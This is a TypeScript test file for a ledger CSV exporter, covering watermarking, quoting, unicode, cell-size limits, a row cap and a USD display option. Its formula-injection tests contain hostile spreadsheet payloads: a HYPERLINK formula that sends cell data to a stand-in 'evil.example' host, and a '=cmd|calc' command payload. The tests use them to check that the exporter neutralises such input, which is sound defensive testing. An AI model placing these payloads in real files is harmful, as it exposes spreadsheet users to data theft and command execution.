import { describe, expect, it } from 'vitest';
import { watermarkLine } from '../common/export/watermark';
import { parseCsv } from '../finance/statement-csv';
import { PKR_DISPLAY, usdDisplay } from '../statements/rules/statement-usd';
import { SheetRuleError } from './rules/sheet-rule-error';
import {
  CSV_BOM,
  CSV_MAX_CELL_CHARS,
  SHEET_CSV_COLUMNS,
  SHEET_CSV_USD_COLUMNS,
  SHEET_EXPORT_CLASS,
  buildSheetCsv,
  sheetCsvFileName,
  usdNoteLine,
  withBom,
  type SheetCsvRow,
} from './sheet-csv';

const WATERMARK = watermarkLine('ACV-0003', new Date('2026-11-19T09:05:00.000Z'), SHEET_EXPORT_CLASS);
const WATERMARK_LINE = '"Confidential, exported by ACV-0003 on 19 Nov 2026 14:05 (Pakistan time)"';
const HEADER = 'date,entry,status,source,account_code,account,description,client_or_vendor,project,employee,currency,rate,debit,credit,base_debit,base_credit';

function row(overrides: Partial<SheetCsvRow> = {}): SheetCsvRow {
  return {
    date: '2026-11-18',
    entryNumber: 'JE-2026-0042',
    status: 'posted',
    source: 'manual',
    accountCode: '5300',
    accountName: 'Software',
    description: 'Internet top-up',
    partyName: null,
    projectCode: null,
    empId: null,
    currency: 'PKR',
    exchangeRate: '1.000000',
    debit: '15000.00',
    credit: '0.00',
    baseDebit: '15000.00',
    baseCredit: '0.00',
    ...overrides,
  };
}

const lines = (csv: string): string[] => csv.split('\r\n');
const build = (rows: SheetCsvRow[]): string => buildSheetCsv(rows, { watermark: WATERMARK });

function thrown(fn: () => unknown): SheetRuleError {
  try {
    fn();
  } catch (error) {
    expect(error).toBeInstanceOf(SheetRuleError);
    return error as SheetRuleError;
  }
  throw new Error('expected an error');
}

/* ------------------------------------------------------------------ the shape of the file */

describe('the file: watermark, header, rows (design 4.8)', () => {
  it('line 1 is the watermark in the plan wording, class CONFIDENTIAL, one quoted cell', () => {
    expect(SHEET_EXPORT_CLASS).toBe('confidential');
    expect(WATERMARK).toBe('Confidential, exported by ACV-0003 on 19 Nov 2026 14:05 (Pakistan time)');
    expect(lines(build([row()]))[0]).toBe(WATERMARK_LINE);
  });

  it('line 2 is the header with the sixteen columns of the design', () => {
    expect([...SHEET_CSV_COLUMNS]).toEqual(HEADER.split(','));
    expect(SHEET_CSV_COLUMNS).toHaveLength(16);
    expect(lines(build([row()]))[1]).toBe(HEADER);
  });

  it('then one line per ledger line, and every line ends with CRLF (the last one too)', () => {
    const csv = build([row(), row({ entryNumber: 'JE-2026-0043' })]);
    expect(csv.endsWith('\r\n')).toBe(true);
    expect(csv).not.toMatch(/(?<!\r)\n/); // no bare line feed outside a quoted cell
    const parts = lines(csv);
    expect(parts).toHaveLength(5); // watermark, header, two rows, the empty piece after the last CRLF
    expect(parts[4]).toBe('');
  });

  it('a ledger line, field by field', () => {
    const csv = build([row({ partyName: 'Acme Traders', projectCode: 'HARBOR', empId: 'ACV-0010' })]);
    expect(lines(csv)[2]).toBe('2026-11-18,JE-2026-0042,posted,manual,5300,Software,Internet top-up,Acme Traders,HARBOR,ACV-0010,PKR,1.000000,15000.00,0.00,15000.00,0.00');
  });

  it('empty client, project and employee are empty cells, and a missing description too', () => {
    expect(lines(build([row({ description: null })]))[2]).toBe('2026-11-18,JE-2026-0042,posted,manual,5300,Software,,,,,PKR,1.000000,15000.00,0.00,15000.00,0.00');
  });

  it('it reads back as a table of 16 columns (the importer\'s own parser)', () => {
    const table = parseCsv(build([row({ partyName: 'Acme, "Traders"', description: 'Line one\nline two' }), row()]));
    expect(table[0]).toEqual(['Confidential, exported by ACV-0003 on 19 Nov 2026 14:05 (Pakistan time)']);
    expect(table[1]).toEqual(HEADER.split(','));
    expect(table[2]).toHaveLength(16);
    expect(table[2][6]).toBe('Line one\nline two');
    expect(table[2][7]).toBe('Acme, "Traders"');
    expect(table[3]).toHaveLength(16);
  });

  it('an empty set is the watermark and the header, nothing else', () => {
    expect(build([])).toBe(`${WATERMARK_LINE}\r\n${HEADER}\r\n`);
  });

  it('a file of PKR rows says nothing about USD', () => {
    expect(build([row(), row({ debit: '0.00', credit: '15000.00', baseDebit: '0.00', baseCredit: '15000.00' })])).not.toContain('USD');
    expect(buildSheetCsv([row()], { watermark: WATERMARK, display: PKR_DISPLAY })).toBe(build([row()]));
  });

  it('the file name has the two days and the class word and nothing else', () => {
    expect(sheetCsvFileName('2026-11-01', '2026-11-30')).toBe('ledger-sheet-2026-11-01-2026-11-30-CONFIDENTIAL.csv');
    expect(sheetCsvFileName(null, '2026-11-30')).toBe('ledger-sheet-start-2026-11-30-CONFIDENTIAL.csv');
    expect(sheetCsvFileName('2026-11-01', null)).toBe('ledger-sheet-2026-11-01-end-CONFIDENTIAL.csv');
    expect(sheetCsvFileName(null, null)).toBe('ledger-sheet-start-end-CONFIDENTIAL.csv');
  });
});

describe('the byte-order mark is added by the caller, in front', () => {
  it('buildSheetCsv adds none; withBom puts CSV_BOM first; line 1 is checked after stripping it', () => {
    const csv = build([row()]);
    expect(CSV_BOM).toBe('\uFEFF');
    expect(csv.charCodeAt(0)).not.toBe(0xfeff);
    const file = withBom(csv);
    expect(file.charCodeAt(0)).toBe(0xfeff);
    expect(file.slice(1)).toBe(csv);
    expect(file.replace(/^\uFEFF/, '').split('\r\n')[0]).toBe(WATERMARK_LINE);
    expect(Buffer.from(file, 'utf8').subarray(0, 3)).toEqual(Buffer.from([0xef, 0xbb, 0xbf]));
  });
});

/* ------------------------------------------------------------------ numbers */

describe('amounts are real numbers, not text and not formulas', () => {
  it('a negative amount keeps its minus sign and is not prefixed', () => {
    const cells = parseCsv(build([row({ debit: '-12500.00', baseDebit: '-12500.00', credit: '-0.01', baseCredit: '-0.01' })]))[2];
    expect(cells.slice(12)).toEqual(['-12500.00', '-0.01', '-12500.00', '-0.01']);
    expect(lines(build([row({ debit: '-12500.00' })]))[2]).toContain(',-12500.00,0.00,');
  });

  it('zero, large and 1-decimal amounts are written as they came', () => {
    const cells = parseCsv(build([row({ debit: '0.00', credit: '999999999999.99', baseDebit: '0', baseCredit: '12.5' })]))[2];
    expect(cells.slice(12)).toEqual(['0.00', '999999999999.99', '0', '12.5']);
  });

  it('an amount that is not a number is neutralised like text (the file can never run it)', () => {
    const cells = parseCsv(build([row({ debit: '=1+1', credit: '-abc', baseDebit: '+5', baseCredit: '@SUM(A1)' })]))[2];
    expect(cells.slice(12)).toEqual(["'=1+1", "'-abc", "'+5", "'@SUM(A1)"]);
  });

  it('the exchange rate keeps its six decimals', () => {
    expect(parseCsv(build([row({ currency: 'USD', exchangeRate: '281.000000' })]))[2][11]).toBe('281.000000');
  });

  it('USD lines show both the entry-currency and the PKR amounts', () => {
    const cells = parseCsv(build([row({ currency: 'USD', exchangeRate: '281.000000', debit: '100.00', baseDebit: '28100.00' })]))[2];
    expect(cells.slice(10)).toEqual(['USD', '281.000000', '100.00', '0.00', '28100.00', '0.00']);
  });
});

/* ------------------------------------------------------------------ hostile text */

describe('formula injection: a text cell can never run as a formula', () => {
  const descriptionOf = (description: string): string => parseCsv(build([row({ description })]))[2][6];

  it('=HYPERLINK(...) in a description gets a leading apostrophe and is quoted', () => {
    const text = '=HYPERLINK("http://evil.example/steal?d="&A1,"Click")';
    const csv = build([row({ description: text })]);
    expect(lines(csv)[2]).toContain(`,"'=HYPERLINK(""http://evil.example/steal?d=""&A1,""Click"")",`);
    expect(descriptionOf(text)).toBe(`'${text}`);
  });

  it('= + - @ at the start are prefixed', () => {
    for (const bad of ['=cmd|calc', '+1+1', '-2+3', '@SUM(A1:A9)', '=1+1']) expect(descriptionOf(bad)).toBe(`'${bad}`);
  });

  it('a tab or a carriage return at the start is prefixed', () => {
    expect(descriptionOf('\t=1+1')).toBe("'\t=1+1");
    expect(descriptionOf('\r=1+1')).toBe("'\r=1+1");
  });

  it('full-width look-alikes and the Unicode minus are neutralised too', () => {
    for (const bad of ['＝HYPERLINK("x")', '＋1', '－2', '＠SUM(A1)', '−5+1']) expect(descriptionOf(bad)).toBe(`'${bad}`);
  });

  it('a formula character after spaces or invisible characters is neutralised', () => {
    for (const bad of ['   =1+1', '\u00A0=1+1', '\u2003+1', '\u0001=1+1', ' \t@x']) expect(descriptionOf(bad).startsWith("'")).toBe(true);
  });

  it('the same for every text column, not only the description', () => {
    const cells = parseCsv(
      build([row({ entryNumber: '=A1', status: '+b', source: '-c', accountCode: '@d', accountName: '=SUM(A1)', description: '=x', partyName: '=Acme', projectCode: '=P', empId: '=E', currency: '=C', exchangeRate: '=R' })]),
    )[2];
    for (const cell of cells.slice(1, 12)) expect(cell.startsWith("'")).toBe(true);
    expect(cells[0]).toBe('2026-11-18');
  });

  it('an ordinary hyphen or plus inside the text is left alone', () => {
    expect(descriptionOf('Top-up + fees (Q4) = ok')).toBe('Top-up + fees (Q4) = ok');
    expect(descriptionOf('5 - 3')).toBe('5 - 3');
  });

  it('a hostile watermark argument is neutralised too', () => {
    const csv = buildSheetCsv([], { watermark: '=cmd|calc' });
    expect(lines(csv)[0]).toBe("'=cmd|calc");
  });
});

describe('quotes, commas, line breaks and unicode', () => {
  const cell = (index: number, r: SheetCsvRow) => parseCsv(build([r]))[2][index];

  it('a comma, a quote or a line break makes the cell quoted, quotes doubled, and it reads back the same', () => {
    expect(cell(6, row({ description: 'Ads, "Harbor" launch' }))).toBe('Ads, "Harbor" launch');
    expect(cell(6, row({ description: 'two\nlines' }))).toBe('two\nlines');
    expect(cell(6, row({ description: 'win\r\nline' }))).toBe('win\r\nline');
    expect(lines(build([row({ description: 'Ads, "Harbor"' })]))[2]).toContain('"Ads, ""Harbor"""');
  });

  it('unicode text is written as it is (names in Urdu, Chinese, accents, emoji)', () => {
    expect(cell(7, row({ partyName: 'احمد ٹریڈرز' }))).toBe('احمد ٹریڈرز');
    expect(cell(6, row({ description: 'Café 日本語 😀 naïve' }))).toBe('Café 日本語 😀 naïve');
    expect(cell(5, row({ accountName: 'Ünïcödé' }))).toBe('Ünïcödé');
  });

  it('control characters are removed (NUL, bell, DEL, the C1 range); tab and line breaks stay', () => {
    expect(cell(6, row({ description: 'a\u0000b\u0007c\u007fd\u0085e\u009ff' }))).toBe('abcdef');
    expect(cell(6, row({ description: 'a\tb' }))).toBe('a\tb');
  });

  it('a lone quote, a lone comma and an empty string are fine', () => {
    expect(cell(6, row({ description: '"' }))).toBe('"');
    expect(cell(6, row({ description: ',' }))).toBe(',');
    expect(cell(6, row({ description: '' }))).toBe('');
  });
});

describe('huge text', () => {
  it('a cell is cut at 32,000 characters (a spreadsheet cell holds 32,767)', () => {
    expect(CSV_MAX_CELL_CHARS).toBe(32_000);
    const huge = 'x'.repeat(1_000_000);
    const csv = build([row({ description: huge })]);
    expect(csv.length).toBeLessThan(33_500 + 300);
    expect(parseCsv(csv)[2][6]).toHaveLength(32_000);
  });

  it('a cell of exactly 32,000 characters is untouched', () => {
    expect(parseCsv(build([row({ description: 'y'.repeat(32_000) })]))[2][6]).toHaveLength(32_000);
  });

  it('the cut never leaves half of an emoji', () => {
    const text = `${'a'.repeat(31_999)}😀${'b'.repeat(10)}`;
    const out = parseCsv(build([row({ description: text })]))[2][6];
    expect(out).toHaveLength(31_999);
    expect(out).not.toMatch(/[\uD800-\uDBFF]$/);
  });

  it('a huge formula is cut and is still neutralised', () => {
    const out = parseCsv(build([row({ description: `=${'1+'.repeat(500_000)}` })]))[2][6];
    expect(out.startsWith("'=1+1+")).toBe(true);
    expect(out.length).toBeLessThanOrEqual(32_001);
  });

  it('the cut is by cell: a row with several huge cells is bounded', () => {
    const huge = 'z'.repeat(200_000);
    const csv = build([row({ description: huge, partyName: huge, accountName: huge })]);
    expect(csv.length).toBeLessThan(3 * 32_000 + 1000);
  });
});

/* ------------------------------------------------------------------ the cap and many rows */

describe('the 20,000 line cap', () => {
  it('20,000 lines are written (and in well under a second)', () => {
    const rows = Array.from({ length: 20_000 }, (_, i) => row({ entryNumber: `JE-2026-${String(i + 1).padStart(5, '0')}` }));
    const started = Date.now();
    const csv = build(rows);
    expect(Date.now() - started).toBeLessThan(3000);
    expect(lines(csv)).toHaveLength(20_000 + 3);
  });

  it('20,001 lines are refused with 400 too_many_rows and the total', () => {
    const rows = Array.from({ length: 20_001 }, () => row());
    const error = thrown(() => build(rows));
    expect(error.status).toBe(400);
    expect(error.code).toBe('too_many_rows');
    expect(error.extra).toEqual({ total: 20_001 });
    expect(error.message).toBe('This export has 20,001 lines. Narrow the dates so it has at most 20,000');
  });
});

/* ------------------------------------------------------------------ USD display */

describe('USD display: an optional switch that adds two converted columns and states the rate', () => {
  const display = usdDisplay('283.5', '2026-11-19');
  const usdFile = (rows: SheetCsvRow[]) => buildSheetCsv(rows, { watermark: WATERMARK, display });

  it('the rate is stated on line 2, with its day, after the watermark', () => {
    const csv = usdFile([row()]);
    expect(lines(csv)[0]).toBe(WATERMARK_LINE);
    expect(lines(csv)[1]).toBe(
      '"Amounts are PKR. The last two columns are converted to USD at 283.500000 PKR per USD (rate of 2026-11-19), line by line, so their sum can differ from the converted total by a few cents."',
    );
    expect(usdNoteLine(display)).toBe(parseCsv(csv)[1][0]);
  });

  it('the header gets the two extra columns after the PKR columns; the PKR columns are all still there', () => {
    const header = parseCsv(usdFile([row()]))[2];
    expect(header).toEqual([...SHEET_CSV_COLUMNS, 'display_debit_usd', 'display_credit_usd']);
    expect([...SHEET_CSV_USD_COLUMNS]).toEqual(['display_debit_usd', 'display_credit_usd']);
    expect(header.slice(0, 16)).toEqual(HEADER.split(','));
  });

  it('each line is converted from its PKR amount at the one rate, rounded half away from zero to the cent', () => {
    const cells = parseCsv(usdFile([row({ baseDebit: '28350.00', baseCredit: '0.00' }), row({ baseDebit: '100.00', baseCredit: '0.00' }), row({ baseDebit: '0.00', baseCredit: '-100.00', credit: '-100.00' })]));
    expect(cells[3].slice(14)).toEqual(['28350.00', '0.00', '100.00', '0.00']);
    expect(cells[4].slice(16)).toEqual(['0.35', '0.00']); // 100 / 283.5 = 0.3527
    expect(cells[5].slice(16)).toEqual(['0.00', '-0.35']);
  });

  it('the PKR columns are the exact figures, whatever the display (nothing is converted in place)', () => {
    const pkr = parseCsv(build([row()]))[2].slice(0, 16);
    const usd = parseCsv(usdFile([row()]))[3].slice(0, 16);
    expect(usd).toEqual(pkr);
  });

  it('an empty set in USD is the watermark, the note and the header', () => {
    expect(lines(usdFile([]))).toHaveLength(4);
  });

  it('a file asked in PKR has no USD column and no rate line even when a display object is passed', () => {
    const csv = buildSheetCsv([row()], { watermark: WATERMARK, display: PKR_DISPLAY });
    expect(csv).not.toContain('USD');
    expect(lines(csv)[1]).toBe(HEADER);
  });

  it('the file name never holds the currency', () => {
    expect(sheetCsvFileName('2026-11-01', '2026-11-30')).not.toMatch(/usd/i);
  });

  it('a rate with no day states only the rate', () => {
    expect(usdNoteLine({ currency: 'USD', rate: '281.000000', rateDate: null })).toBe(
      'Amounts are PKR. The last two columns are converted to USD at 281.000000 PKR per USD, line by line, so their sum can differ from the converted total by a few cents.',
    );
  });
});
